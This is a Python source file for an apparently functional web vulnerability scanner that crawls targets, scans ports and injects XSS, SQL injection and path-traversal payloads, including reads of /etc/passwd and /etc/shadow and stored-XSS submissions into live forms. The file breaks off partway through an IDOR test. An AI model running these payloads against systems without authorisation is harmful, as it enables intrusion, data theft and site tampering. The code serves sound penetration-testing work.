"""
Advanced VAPT Scanner Engine v2.0
Comprehensive real-world vulnerability detection.
"""

import socket
import ssl
import urllib.request
import urllib.parse
import urllib.error
import re
import json
import time
import threading
from datetime import datetime
from urllib.parse import urlparse, urljoin, parse_qs, urlencode


# ─── HTTP Client ─────────────────────────────────────────────────────────────

class HTTPClient:
    """Robust HTTP client with cookie jar, gzip, and POST support."""

    def __init__(self, timeout=10):
        self.timeout = timeout
        self.cookies = {}
        self.session_headers = {
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
                          '(KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.5',
            'Accept-Encoding': 'gzip, deflate',
            'Connection': 'keep-alive',
        }
        self._ssl_ctx = ssl.create_default_context()
        self._ssl_ctx.check_hostname = False
        self._ssl_ctx.verify_mode = ssl.CERT_NONE

    def _merge_cookies(self, response_headers):
        for key, value in response_headers.items():
            if key.lower() == 'set-cookie':
                parts = value.split(';')[0].strip()
                if '=' in parts:
                    cname, cval = parts.split('=', 1)
                    self.cookies[cname.strip()] = cval.strip()

    def _cookie_header(self):
        if not self.cookies:
            return ''
        return '; '.join(f'{k}={v}' for k, v in self.cookies.items())

    def request(self, url, method='GET', data=None, extra_headers=None, timeout=None):
        try:
            headers = dict(self.session_headers)
            if extra_headers:
                headers.update(extra_headers)
            cookie_str = self._cookie_header()
            if cookie_str:
                headers['Cookie'] = cookie_str

            post_data = None
            if data and method == 'POST':
                if isinstance(data, dict):
                    post_data = urllib.parse.urlencode(data).encode('utf-8')
                    headers['Content-Type'] = 'application/x-www-form-urlencoded'
                else:
                    post_data = data.encode('utf-8') if isinstance(data, str) else data

            handler = urllib.request.HTTPSHandler(context=self._ssl_ctx)
            opener = urllib.request.build_opener(handler)
            req = urllib.request.Request(url, data=post_data, headers=headers, method=method)

            with opener.open(req, timeout=timeout or self.timeout) as resp:
                raw = resp.read(65536)
                content_encoding = resp.headers.get('Content-Encoding', '')
                if 'gzip' in content_encoding:
                    import gzip
                    try:
                        raw = gzip.decompress(raw)
                    except Exception:
                        pass
                body = raw.decode('utf-8', errors='ignore')
                resp_headers = dict(resp.headers)
                self._merge_cookies(resp_headers)
                return {'status': resp.status, 'headers': resp_headers,
                        'body': body, 'url': resp.url, 'ok': True}

        except urllib.error.HTTPError as e:
            body = ''
            try:
                body = e.read(16384).decode('utf-8', errors='ignore')
            except Exception:
                pass
            return {'status': e.code, 'headers': dict(e.headers) if e.headers else {},
                    'body': body, 'url': url, 'ok': False}
        except Exception as e:
            return {'status': 0, 'headers': {}, 'body': '', 'url': url,
                    'ok': False, 'error': str(e)}


# ─── Main Scanner ─────────────────────────────────────────────────────────────

class VAPTScanner:

    XSS_PAYLOADS = [
        '<script>alert(1)</script>',
        '<script>alert("XSS")</script>',
        '"><script>alert(1)</script>',
        "'><script>alert(1)</script>",
        '" onmouseover="alert(1)',
        "' onmouseover='alert(1)",
        '" onfocus="alert(1)" autofocus="',
        '<img src=x onerror=alert(1)>',
        '<img src="x" onerror="alert(1)">',
        '<svg onload=alert(1)>',
        '<svg/onload=alert(1)>',
        '<body onload=alert(1)>',
        '<ScRiPt>alert(1)</ScRiPt>',
        '"><img src=x onerror=alert`1`>',
        '"><a href="javascript:alert(1)">click</a>',
        '"><svg onload=alert(1)>',
        '\';alert(1);//',
        '";alert(1);//',
        '<iframe src="javascript:alert(1)">',
        '<<script>alert(1)//<</script>',
        '<input type="text" value="" onfocus="alert(1)" autofocus>',
    ]

    SQLI_PAYLOADS = [
        "'",
        "''",
        "`",
        "1'",
        '1"',
        "' OR '1'='1",
        "' OR '1'='1'--",
        "' OR '1'='1'#",
        "' OR 1=1--",
        "' OR 1=1#",
        "' OR 1=1/*",
        '" OR "1"="1',
        '" OR 1=1--',
        "1 OR 1=1",
        "1' OR '1'='1",
        "admin'--",
        "admin'#",
        "' OR 'x'='x",
        "' UNION SELECT NULL--",
        "' UNION SELECT NULL,NULL--",
        "' UNION SELECT NULL,NULL,NULL--",
        "1 UNION SELECT NULL--",
        "1' UNION SELECT 1--",
        "1' UNION SELECT 1,2--",
        "1' UNION SELECT 1,2,3--",
        "1' UNION SELECT user(),version(),database()--",
        "' AND EXTRACTVALUE(1,CONCAT(0x7e,VERSION()))--",
        "' AND UPDATEXML(1,CONCAT(0x7e,DATABASE()),1)--",
        "1 AND 1=CONVERT(int,@@version)--",
        "' AND (SELECT * FROM (SELECT COUNT(*),CONCAT(VERSION(),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)--",
    ]

    SQLI_ERROR_PATTERNS = [
        r"you have an error in your sql syntax",
        r"warning:\s*mysql",
        r"mysql_fetch",
        r"mysql_num_rows",
        r"mysql_query",
        r"supplied argument is not a valid mysql",
        r"unclosed quotation mark after the character string",
        r"quoted string not properly terminated",
        r"microsoft ole db provider for sql server",
        r"odbc sql server driver",
        r"mssql_query",
        r"\[microsoft\]\[odbc",
        r"ora-\d{5}",
        r"oracle error",
        r"pg::syntax",
        r"psql.*error",
        r"unterminated quoted string at or near",
        r"invalid input syntax for",
        r"sqlite.*error",
        r"near \".*?\": syntax error",
        r"pdoexception",
        r"sql syntax.*?near",
        r"syntax error.*?sql",
        r"unexpected end of sql command",
        r"sql command not properly ended",
        r"unrecognized token",
        r"root@localhost",
        r"information_schema",
        r"@@version",
        r"@@datadir",
        r"com\.mysql\.jdbc",
        r"org\.hibernate",
        r"jdbc\.mysql",
    ]

    LFI_PAYLOADS = [
        '../../etc/passwd',
        '../../../etc/passwd',
        '../../../../etc/passwd',
        '../../../../../etc/passwd',
        '../../../../../../etc/passwd',
        '/etc/passwd',
        '../../etc/shadow',
        '../../windows/win.ini',
        '../../windows/system32/drivers/etc/hosts',
        '....//....//etc/passwd',
        '..%2F..%2Fetc%2Fpasswd',
        '%2e%2e%2f%2e%2e%2fetc%2fpasswd',
        'php://filter/convert.base64-encode/resource=index.php',
        'php://filter/read=convert.base64-encode/resource=../config.php',
        'file:///etc/passwd',
        '..././..././etc/passwd',
        '..%252f..%252fetc%252fpasswd',
    ]

    COMMON_DIRS = [
        'admin', 'administrator', 'login', 'wp-admin', 'wp-login.php',
        'phpmyadmin', 'pma', 'mysql', 'api', 'v1', 'v2', 'rest',
        'backup', 'backups', 'bak', 'config', 'configuration',
        'test', 'testing', 'dev', 'development', 'staging',
        'uploads', 'upload', 'files', 'file', 'media',
        'static', 'assets', 'public',
        'dashboard', 'panel', 'cp', 'controlpanel', 'manage', 'console',
        '.git', '.git/config', '.git/HEAD', '.env', '.env.backup',
        '.htaccess', '.htpasswd',
        'robots.txt', 'sitemap.xml', 'crossdomain.xml',
        'server-status', 'server-info',
        'phpinfo.php', 'info.php', 'test.php', 'debug.php',
        'readme.txt', 'README.md', 'CHANGELOG.txt',
        'web.config', 'composer.json', 'package.json',
        'log', 'logs', 'error.log', 'access.log',
        'tmp', 'temp', 'cache',
        'user', 'users', 'account', 'accounts', 'profile',
        'secured', 'secure',
        'AJAX', 'ajax', 'hpp', 'userinfo.php', 'guestbook.php',
        'comment.php', 'listproducts.php', 'artists.php', 'showimage.php',
        'search.php', 'login.php', 'signup.php', 'register.php',
    ]

    API_PATTERNS = [
        '/api/', '/api/v1/', '/api/v2/', '/api/v3/', '/rest/', '/restapi/',
        '/graphql', '/graphiql', '/swagger', '/swagger-ui', '/swagger.json',
        '/api-docs', '/openapi.json',
        '/api/users', '/api/user', '/api/auth', '/api/login',
        '/api/admin', '/api/config', '/api/data',
        '/api/products', '/api/orders', '/api/customers',
        '/api/search', '/api/upload', '/api/export',
        '/v1/users', '/v2/users', '/api/me', '/api/profile',
    ]

    COMMON_PORTS = [
        21, 22, 23, 25, 53, 80, 110, 135, 139, 143,
        443, 445, 993, 995, 1433, 1521, 3000, 3306,
        3389, 4000, 5000, 5432, 5900, 6379, 8000,
        8080, 8443, 8888, 9200, 27017
    ]

    def __init__(self, target, scan_type='full', wordlist=''):
        self.target = target.strip()
        self.scan_type = scan_type
        self.wordlist = wordlist
        if '://' not in self.target:
            self.target = 'http://' + self.target
        self.parsed = urlparse(self.target)
        self.hostname = self.parsed.hostname or self.target
        self.base_url = f"{self.parsed.scheme}://{self.parsed.netloc}"
        self.http = HTTPClient(timeout=10)
        self._crawled_urls = []
        self._crawled_forms = []
        self._crawled_params = {}

    # ── Helpers ───────────────────────────────────────────────────────────────

    def _req(self, url, method='GET', data=None, extra_headers=None, timeout=None):
        return self.http.request(url, method=method, data=data,
                                 extra_headers=extra_headers, timeout=timeout)

    def _inject_param(self, url, param, value):
        parsed = urlparse(url)
        params = parse_qs(parsed.query, keep_blank_values=True)
        params[param] = [value]
        new_query = urlencode(params, doseq=True)
        return parsed._replace(query=new_query).geturl()

    def _extract_params(self, url):
        return list(parse_qs(urlparse(url).query).keys())

    def _is_same_host(self, url):
        try:
            return urlparse(url).hostname == self.hostname
        except Exception:
            return False

    def _normalize_url(self, url, base=None):
        base = base or self.base_url
        url = url.strip()
        if url.startswith('//'):
            url = self.parsed.scheme + ':' + url
        elif url.startswith('/'):
            url = self.base_url + url
        elif not url.startswith('http'):
            url = urljoin(base + '/', url)
        return url.split('#')[0].rstrip('/')

    # ── Phase 1: Reconnaissance ───────────────────────────────────────────────

    def detect_technologies(self):
        result = {'server': '', 'cms': '', 'frameworks': [],
                  'languages': [], 'headers': {}, 'interesting_headers': {}}
        resp = self._req(self.base_url)
        if not resp or resp.get('status', 0) == 0:
            return result

        headers_raw = resp.get('headers', {})
        headers = {k.lower(): v for k, v in headers_raw.items()}
        body = resp.get('body', '')
        body_lower = body.lower()
        result['headers'] = headers_raw
        result['server'] = headers.get('server', 'Unknown')
        result['powered_by'] = headers.get('x-powered-by', '')

        cms_sigs = {
            'WordPress': ['wp-content', 'wp-includes', 'wp-json', 'wordpress'],
            'Joomla': ['joomla', '/components/com_', '/modules/mod_'],
            'Drupal': ['drupal', 'sites/default', 'drupal.js'],
            'Magento': ['magento', 'mage/cookies'],
            'OpenCart': ['opencart', 'route=common'],
        }
        for cms, sigs in cms_sigs.items():
            if any(s in body_lower for s in sigs):
                result['cms'] = cms
                break

        fw_sigs = {
            'Django': ['csrfmiddlewaretoken', '__django_session'],
            'Laravel': ['laravel_session', 'xsrf-token'],
            'Ruby on Rails': ['x-runtime', 'authenticity_token'],
            'ASP.NET': ['__viewstate', '__eventvalidation'],
            'Spring': ['jsessionid'],
            'Symfony': ['_token'],
        }
        for fw, sigs in fw_sigs.items():
            if any(s.lower() in body_lower or s.lower() in str(headers).lower() for s in sigs):
                result['frameworks'].append(fw)

        lang_sigs = {
            'PHP': ['.php', 'x-powered-by: php'],
            'Python': ['wsgi', 'django', 'flask'],
            'Node.js': ['x-powered-by: express'],
            'Java': ['jsessionid', '.jsp', '.do'],
            'ASP.NET': ['.aspx', '.asmx', '__viewstate'],
        }
        for lang, sigs in lang_sigs.items():
            if any(s.lower() in body_lower or s.lower() in str(headers).lower() for s in sigs):
                result['languages'].append(lang)
        result['languages'] = list(dict.fromkeys(result['languages']))

        sec_headers = ['x-frame-options', 'content-security-policy', 'x-xss-protection',
                       'strict-transport-security', 'x-content-type-options',
                       'referrer-policy', 'permissions-policy']
        result['interesting_headers'] = {h: headers.get(h, 'MISSING') for h in sec_headers}
        result['cookie_flags'] = {
            'httponly': 'httponly' in headers.get('set-cookie', '').lower(),
            'secure': 'secure' in headers.get('set-cookie', '').lower(),
            'samesite': 'samesite' in headers.get('set-cookie', '').lower(),
        }
        return result

    def crawl(self, max_depth=3, max_links=80):
        visited = set()
        found_links = []
        found_forms = []
        param_map = {}
        queue = [(self.base_url, 0)]

        while queue and len(found_links) < max_links:
            url, depth = queue.pop(0)
            url_clean = url.split('#')[0]
            if url_clean in visited or depth > max_depth:
                continue
            visited.add(url_clean)

            resp = self._req(url_clean, timeout=8)
            if not resp or resp['status'] == 0:
                continue

            body = resp.get('body', '')
            base_for_links = resp.get('url', url_clean)

            params = self._extract_params(url_clean)
            if params:
                param_map[url_clean] = params

            raw_links = re.findall(r'href\s*=\s*["\']([^"\'#][^"\']*)["\']', body, re.IGNORECASE)
            raw_links += re.findall(r'action\s*=\s*["\']([^"\']*)["\']', body, re.IGNORECASE)
            raw_links += re.findall(r'src\s*=\s*["\']([^"\']*\.php[^"\']*)["\']', body, re.IGNORECASE)

            for raw in raw_links:
                raw = raw.strip()
                if not raw or raw.startswith('mailto:') or raw.startswith('tel:'):
                    continue
                try:
                    abs_link = self._normalize_url(raw, base_for_links)
                    if self._is_same_host(abs_link) and abs_link not in visited:
                        found_links.append(abs_link)
                        if depth + 1 <= max_depth:
                            queue.append((abs_link, depth + 1))
                        lp = self._extract_params(abs_link)
                        if lp:
                            param_map[abs_link] = lp
                except Exception:
                    continue

            form_blocks = re.findall(r'<form[^>]*>(.*?)</form>', body, re.DOTALL | re.IGNORECASE)
            for form_html in form_blocks:
                action_m = re.search(r'action\s*=\s*["\']([^"\']*)["\']', form_html, re.IGNORECASE)
                method_m = re.search(r'method\s*=\s*["\']([^"\']*)["\']', form_html, re.IGNORECASE)
                action = action_m.group(1) if action_m else url_clean
                method = method_m.group(1).upper() if method_m else 'GET'
                try:
                    abs_action = self._normalize_url(action, base_for_links)
                except Exception:
                    abs_action = url_clean

                inputs = []
                for inp in re.finditer(
                    r'<input[^>]*name\s*=\s*["\']([^"\']*)["\'][^>]*(?:value\s*=\s*["\']([^"\']*)["\'])?',
                    form_html, re.IGNORECASE
                ):
                    inputs.append({'name': inp.group(1), 'value': inp.group(2) or ''})
                for sel in re.finditer(r'<select[^>]*name\s*=\s*["\']([^"\']*)["\']', form_html, re.IGNORECASE):
                    inputs.append({'name': sel.group(1), 'value': '1'})
                for ta in re.finditer(r'<textarea[^>]*name\s*=\s*["\']([^"\']*)["\']', form_html, re.IGNORECASE):
                    inputs.append({'name': ta.group(1), 'value': 'test'})

                if inputs:
                    found_forms.append({
                        'action': abs_action,
                        'method': method,
                        'inputs': inputs,
                        'source_url': url_clean
                    })

        self._crawled_urls = list(dict.fromkeys(found_links))
        self._crawled_forms = found_forms
        self._crawled_params = param_map

        return {
            'links': self._crawled_urls,
            'forms': found_forms,
            'pages_crawled': len(visited),
            'param_urls': param_map
        }

    def discover_subdomains(self):
        common_subs = [
            'www', 'mail', 'ftp', 'admin', 'api', 'dev', 'staging', 'test',
            'portal', 'vpn', 'remote', 'blog', 'shop', 'app', 'secure',
            'auth', 'cdn', 'static', 'media', 'm', 'mobile', 'beta',
        ]
        found = []
        base_domain = '.'.join(self.hostname.split('.')[-2:]) if '.' in self.hostname else self.hostname
        for sub in common_subs:
            subdomain = f'{sub}.{base_domain}'
            try:
                ip = socket.gethostbyname(subdomain)
                found.append({'subdomain': subdomain, 'ip': ip, 'status': 'resolved'})
            except socket.gaierror:
                pass
        return {'found': found, 'checked': len(common_subs), 'base_domain': base_domain}

    def fuzz_directories(self, wordlist=''):
        dirs_to_check = list(self.COMMON_DIRS)
        if wordlist:
            extras = [w.strip().lstrip('/') for w in wordlist.split('\n') if w.strip()]
            dirs_to_check.extend(extras)
        dirs_to_check = list(dict.fromkeys(dirs_to_check))

        found = []
        interesting = []
        for path in dirs_to_check:
            url = f"{self.base_url}/{path.lstrip('/')}"
            resp = self._req(url, timeout=6)
            if not resp or resp['status'] in [0, 404]:
                continue
            entry = {
                'path': path, 'url': url,
                'status': resp['status'],
                'size': len(resp.get('body', '')),
                'interesting': resp['status'] in [200, 201, 301, 302, 303, 307, 401, 403, 500]
            }
            if any(kw in path for kw in ['.env', '.git', 'phpinfo', 'backup', 'config', 'passwd']):
                entry['critical'] = True
                entry['note'] = 'Sensitive file/directory exposed!'
            found.append(entry)
            if entry['interesting']:
                interesting.append(entry)
        return {'found': found, 'total_checked': len(dirs_to_check), 'interesting': interesting}

    # ── Phase 2: Enumeration ──────────────────────────────────────────────────

    def scan_ports(self):
        open_ports = []
        try:
            host_ip = socket.gethostbyname(self.hostname)
        except socket.gaierror:
            host_ip = self.hostname

        results = {}
        def check_port(port):
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(1.5)
                r = sock.connect_ex((self.hostname, port))
                sock.close()
                results[port] = (r == 0)
            except Exception:
                results[port] = False

        threads = [threading.Thread(target=check_port, args=(p,)) for p in self.COMMON_PORTS]
        for t in threads:
            t.daemon = True
            t.start()
        for t in threads:
            t.join(timeout=3)

        open_ports = [p for p in self.COMMON_PORTS if results.get(p)]
        closed_ports = [p for p in self.COMMON_PORTS if not results.get(p)]
        return {'host': self.hostname, 'ip': host_ip,
                'open': open_ports, 'closed': closed_ports,
                'total_scanned': len(self.COMMON_PORTS)}

    def enumerate_services(self, open_ports):
        services = {}
        port_map = {
            21: 'FTP', 22: 'SSH', 23: 'Telnet', 25: 'SMTP', 53: 'DNS',
            80: 'HTTP', 110: 'POP3', 135: 'RPC', 139: 'NetBIOS', 143: 'IMAP',
            443: 'HTTPS', 445: 'SMB', 993: 'IMAPS', 995: 'POP3S',
            1433: 'MSSQL', 1521: 'Oracle', 3000: 'HTTP-Dev', 3306: 'MySQL',
            3389: 'RDP', 5000: 'HTTP-Dev', 5432: 'PostgreSQL',
            5900: 'VNC', 6379: 'Redis', 8000: 'HTTP-Alt', 8080: 'HTTP-Alt',
            8443: 'HTTPS-Alt', 9200: 'Elasticsearch', 27017: 'MongoDB'
        }
        for port in open_ports:
            banner = self._grab_banner(self.hostname, port)
            services[port] = {
                'service': port_map.get(port, 'Unknown'),
                'banner': banner,
                'risk': self._assess_service_risk(port)
            }
        return services

    def _grab_banner(self, host, port):
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(2)
            sock.connect((host, port))
            if port in [80, 8080, 8000]:
                sock.send(b"HEAD / HTTP/1.0\r\nHost: " + host.encode() + b"\r\n\r\n")
            elif port == 443:
                return "SSL/TLS Service"
            banner = sock.recv(1024).decode('utf-8', errors='ignore').strip()
            sock.close()
            return banner[:300] if banner else ''
        except Exception:
            return ''

    def _assess_service_risk(self, port):
        high = [23, 21, 3389, 5900, 6379, 27017, 9200]
        medium = [22, 3306, 5432, 1433, 1521, 445, 5000, 3000]
        if port in high:
            return 'High'
        if port in medium:
            return 'Medium'
        return 'Low'

    def detect_os(self):
        os_hints = {'os': 'Unknown', 'confidence': 'Low', 'hints': []}
        resp = self._req(self.base_url)
        if resp:
            server = resp['headers'].get('Server', '').lower()
            if 'win' in server or 'iis' in server:
                os_hints.update({'os': 'Windows', 'confidence': 'Medium'})
                os_hints['hints'].append(f'Server header: {server}')
            elif any(d in server for d in ['ubuntu', 'debian', 'centos', 'fedora', 'red hat']):
                os_hints.update({'os': 'Linux', 'confidence': 'High'})
                os_hints['hints'].append(f'Server header reveals distro: {server}')
            elif 'apache' in server or 'nginx' in server:
                os_hints.update({'os': 'Linux (probable)', 'confidence': 'Medium'})
                os_hints['hints'].append(f'Server: {server}')
        return os_hints

    # ── Phase 3: Vulnerability Scanning ──────────────────────────────────────

    def _collect_targets(self):
        """Build list of all injectable targets from crawled data."""
        targets = []
        # From URL parameters
        for url, params in self._crawled_params.items():
            for param in params:
                targets.append({
                    'url': url, 'param': param,
                    'method': 'GET', 'form_data': None, 'source': 'url_param'
                })
        # From forms
        for form in self._crawled_forms:
            method = form.get('method', 'GET')
            action = form.get('action', self.base_url)
            inputs = form.get('inputs', [])
            base_data = {i['name']: i.get('value', 'test') for i in inputs if i.get('name')}
            for inp in inputs:
                if inp.get('name'):
                    targets.append({
                        'url': action, 'param': inp['name'],
                        'method': method, 'form_data': base_data,
                        'source': 'form', 'all_inputs': inputs
                    })
        # Ensure crawl ran
        if not targets:
            self.crawl(max_depth=3, max_links=60)
            return self._collect_targets()
        return targets

    def _inject(self, url, param, payload, method='GET', form_data=None):
        """Inject payload into a specific parameter."""
        try:
            if method == 'POST' and form_data is not None:
                data = dict(form_data)
                data[param] = payload
                return self._req(url, method='POST', data=data)
            else:
                return self._req(self._inject_param(url, param, payload))
        except Exception:
            return None

    # ── XSS ──────────────────────────────────────────────────────────────────

    def test_xss(self):
        findings = []
        tested = set()
        targets = self._collect_targets()

        for target in targets:
            url, param, method = target['url'], target['param'], target['method']
            key = f"{url}::{param}"
            if key in tested:
                continue
            tested.add(key)

            for payload in self.XSS_PAYLOADS:
                resp = self._inject(url, param, payload, method, target.get('form_data'))
                if not resp or resp['status'] == 0:
                    continue
                evidence = self._xss_reflected(payload, resp.get('body', ''))
                if evidence:
                    findings.append({
                        'type': 'Reflected XSS',
                        'url': url,
                        'parameter': param,
                        'method': method,
                        'payload': payload,
                        'evidence': evidence,
                        'severity': 'High',
                        'cvss': 7.4,
                        'remediation': (
                            'HTML-encode all user output using context-aware encoding. '
                            'Implement Content-Security-Policy header. '
                            'Use framework template escaping (e.g., {{ }} in Jinja2/Django).'
                        )
                    })
                    break

        # DOM XSS check
        for f in self._check_dom_xss():
            findings.append(f)

        # Stored XSS check
        for f in self._test_stored_xss():
            findings.append(f)

        # Deduplicate
        seen, deduped = set(), []
        for f in findings:
            k = f"{f['url']}::{f.get('parameter','')}::{f['type']}"
            if k not in seen:
                seen.add(k)
                deduped.append(f)

        return {
            'findings': deduped,
            'payloads_tested': len(self.XSS_PAYLOADS),
            'targets_tested': len(tested),
            'total_found': len(deduped)
        }

    def _xss_reflected(self, payload, body):
        """Return evidence if payload is dangerously reflected."""
        dangerous_tokens = [
            '<script', 'alert(', 'onerror=', 'onload=', 'onmouseover=',
            'onfocus=', 'javascript:', '<svg', '<img', '<iframe', '<body',
            'alert`', 'onfocus=', 'autofocus'
        ]
        pl = payload.lower()
        bd = body.lower()
        for token in dangerous_tokens:
            if token in pl and token in bd:
                idx = bd.find(token)
                snippet = body[max(0, idx-20):idx+100].replace('\n', ' ')
                return f'Token "{token}" from payload reflected in response: ...{snippet[:120]}...'
        if payload.lower() in bd:
            idx = bd.find(pl)
            return f'Full payload reflected at position {idx}: {body[max(0,idx-10):idx+60][:100]}'
        # Check unencoded angle brackets
        if '<' in payload:
            tag = payload.split('<')[1].split('>')[0].split(' ')[0].lower()
            if tag and f'<{tag}' in bd:
                return f'HTML tag <{tag}> from payload found unencoded in response'
        return None

    def _check_dom_xss(self):
        findings = []
        sinks = [r'document\.write\s*\(', r'innerHTML\s*=', r'outerHTML\s*=',
                 r'eval\s*\(', r'location\.href\s*=', r'document\.location\s*=']
        sources = [r'location\.search', r'location\.hash', r'location\.href',
                   r'document\.referrer', r'document\.URL']
        for url in [self.base_url] + self._crawled_urls[:8]:
            resp = self._req(url)
            if not resp:
                continue
            body = resp.get('body', '')
            s_found = [s for s in sinks if re.search(s, body, re.IGNORECASE)]
            sr_found = [s for s in sources if re.search(s, body, re.IGNORECASE)]
            if s_found and sr_found:
                findings.append({
                    'type': 'DOM-Based XSS (Potential)',
                    'url': url,
                    'parameter': 'N/A (client-side)',
                    'method': 'GET',
                    'payload': 'N/A',
                    'evidence': f'Dangerous sinks: {s_found[:2]} combined with user-controlled sources: {sr_found[:2]}',
                    'severity': 'High',
                    'cvss': 7.4,
                    'remediation': (
                        'Avoid innerHTML/eval with user data. '
                        'Use textContent instead of innerHTML. '
                        'Sanitize with DOMPurify before DOM insertion.'
                    )
                })
                break
        return findings

    def _test_stored_xss(self):
        findings = []
        marker = f'VXSS{int(time.time())}'
        payload = f'<script>alert("{marker}")</script>'
        comment_kws = ['comment', 'message', 'guestbook', 'review', 'feedback',
                       'description', 'note', 'text', 'content', 'body', 'name']

        for form in self._crawled_forms:
            inputs = form.get('inputs', [])
            text_inputs = [i for i in inputs if any(kw in i.get('name','').lower() for kw in comment_kws)]
            if not text_inputs:
                continue
            data = {i['name']: i.get('value', 'test') for i in inputs}
            for ti in text_inputs:
                data[ti['name']] = payload
            resp = self._req(form['action'], method=form.get('method','GET'), data=data)
            if not resp:
                continue
            # Check several pages for the payload persisting
            for check_url in [form['action'], form.get('source_url', ''), self.base_url]:
                if not check_url:
                    continue
                verify = self._req(check_url)
                if verify and marker in verify.get('body', ''):
                    findings.append({
                        'type': 'Stored XSS',
                        'url': form['action'],
                        'parameter': text_inputs[0]['name'],
                        'method': form.get('method', 'GET'),
                        'payload': payload,
                        'evidence': f'Injected marker "{marker}" persists at {check_url}',
                        'severity': 'Critical',
                        'cvss': 9.0,
                        'remediation': (
                            'Sanitize all input before storing to DB. '
                            'HTML-encode on output. '
                            'Implement strict CSP with nonce.'
                        )
                    })
                    break
        return findings

    # ── SQL Injection ─────────────────────────────────────────────────────────

    def test_sqli(self):
        findings = []
        tested = set()
        targets = self._collect_targets()

        for target in targets:
            url, param, method = target['url'], target['param'], target['method']
            key = f"{url}::{param}"
            if key in tested:
                continue
            tested.add(key)

            # 1. Error-based
            f = self._sqli_error(url, param, method, target.get('form_data'))
            if f:
                findings.append(f)
                continue
            # 2. Boolean blind
            f = self._sqli_boolean(url, param, method, target.get('form_data'))
            if f:
                findings.append(f)
                continue
            # 3. Time-based blind
            f = self._sqli_time(url, param, method, target.get('form_data'))
            if f:
                findings.append(f)

        seen, deduped = set(), []
        for f in findings:
            k = f"{f['url']}::{f.get('parameter','')}::{f['type']}"
            if k not in seen:
                seen.add(k)
                deduped.append(f)

        return {
            'findings': deduped,
            'payloads_tested': len(self.SQLI_PAYLOADS),
            'targets_tested': len(tested),
            'total_found': len(deduped)
        }

    def _sqli_error(self, url, param, method, form_data):
        error_triggers = [
            "'", "''", "`", "1'", '1"',
            "' AND EXTRACTVALUE(1,CONCAT(0x7e,VERSION()))--",
            "' AND UPDATEXML(1,CONCAT(0x7e,DATABASE()),1)--",
            "' AND (SELECT * FROM (SELECT COUNT(*),CONCAT(VERSION(),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)--",
            "1 AND 1=CONVERT(int,@@version)--",
        ]
        for payload in error_triggers:
            resp = self._inject(url, param, payload, method, form_data)
            if not resp:
                continue
            body = resp.get('body', '').lower()
            for pattern in self.SQLI_ERROR_PATTERNS:
                m = re.search(pattern, body, re.IGNORECASE)
                if m:
                    return {
                        'type': 'SQL Injection (Error-Based)',
                        'url': url, 'parameter': param,
                        'method': method, 'payload': payload,
                        'evidence': f'SQL error triggered: "{m.group(0)}"',
                        'severity': 'Critical', 'cvss': 9.8,
                        'remediation': (
                            'Use parameterized queries/prepared statements. '
                            'Never concatenate user input into SQL. '
                            'Disable detailed DB error messages in production.'
                        )
                    }
        return None

    def _sqli_boolean(self, url, param, method, form_data):
        try:
            base = self._inject(url, param, '1', method, form_data)
            if not base or len(base.get('body', '')) == 0:
                return None
            base_len = len(base.get('body', ''))

            true_r = self._inject(url, param, "1 AND 1=1", method, form_data)
            false_r = self._inject(url, param, "1 AND 1=2", method, form_data)
            if not true_r or not false_r:
                return None

            true_len = len(true_r.get('body', ''))
            false_len = len(false_r.get('body', ''))
            diff = abs(true_len - false_len)

            if diff > 50 and (diff / max(base_len, 1)) > 0.05:
                return {
                    'type': 'SQL Injection (Boolean-Based Blind)',
                    'url': url, 'parameter': param,
                    'method': method, 'payload': '1 AND 1=1 vs 1 AND 1=2',
                    'evidence': (
                        f'Response differs between TRUE ({true_len}B) and '
                        f'FALSE ({false_len}B) conditions. Delta: {diff}B'
                    ),
                    'severity': 'Critical', 'cvss': 9.1,
                    'remediation': (
                        'Use parameterized queries. '
                        'Validate and whitelist all numeric inputs.'
                    )
                }
        except Exception:
            pass
        return None

    def _sqli_time(self, url, param, method, form_data):
        payloads = [
            ("1 AND SLEEP(4)--", 4),
            ("1' AND SLEEP(4)--", 4),
            ("'; WAITFOR DELAY '0:0:4'--", 4),
            ("1; WAITFOR DELAY '0:0:4'--", 4),
        ]
        for payload, delay in payloads:
            try:
                t0 = time.time()
                resp = self._inject(url, param, payload, method, form_data)
                elapsed = time.time() - t0
                if elapsed >= delay - 0.5 and elapsed < delay + 6:
                    return {
                        'type': 'SQL Injection (Time-Based Blind)',
                        'url': url, 'parameter': param,
                        'method': method, 'payload': payload,
                        'evidence': f'Response delayed {elapsed:.2f}s with SLEEP({delay}) payload',
                        'severity': 'Critical', 'cvss': 9.1,
                        'remediation': 'Use prepared statements. Restrict DB user privileges.'
                    }
            except Exception:
                continue
        return None

    # ── LFI / Path Traversal ──────────────────────────────────────────────────

    def test_lfi(self):
        findings = []
        tested = set()
        targets = self._collect_targets()
        lfi_indicators = [
            'root:x:', 'root:0:0:', '/bin/bash', '/bin/sh',
            '[boot loader]', '[operating systems]', 'extension=',
            '<?php', '# /etc/hosts', '127.0.0.1', 'localhost'
        ]

        for target in targets:
            url, param, method = target['url'], target['param'], target['method']
            key = f"{url}::{param}"
            if key in tested:
                continue
            tested.add(key)

            for payload in self.LFI_PAYLOADS:
                resp = self._inject(url, param, payload, method, target.get('form_data'))
                if not resp or resp['status'] == 0:
                    continue
                body = resp.get('body', '')
                matched = [ind for ind in lfi_indicators if ind.lower() in body.lower()]
                if matched:
                    findings.append({
                        'type': 'Local File Inclusion / Path Traversal',
                        'url': url, 'parameter': param,
                        'method': method, 'payload': payload,
                        'evidence': f'File content found: {matched[:3]}',
                        'severity': 'Critical', 'cvss': 9.1,
                        'remediation': (
                            'Validate file paths against a whitelist. '
                            'Use basename() and realpath(). '
                            'Never pass user input to file-reading functions.'
                        )
                    })
                    break

        seen, deduped = set(), []
        for f in findings:
            k = f"{f['url']}::{f.get('parameter','')}::{f['type']}"
            if k not in seen:
                seen.add(k)
                deduped.append(f)

        return {'findings': deduped, 'targets_tested': len(tested), 'total_found': len(deduped)}

    # ── IDOR ──────────────────────────────────────────────────────────────────

    def test_idor(self):
        findings = []
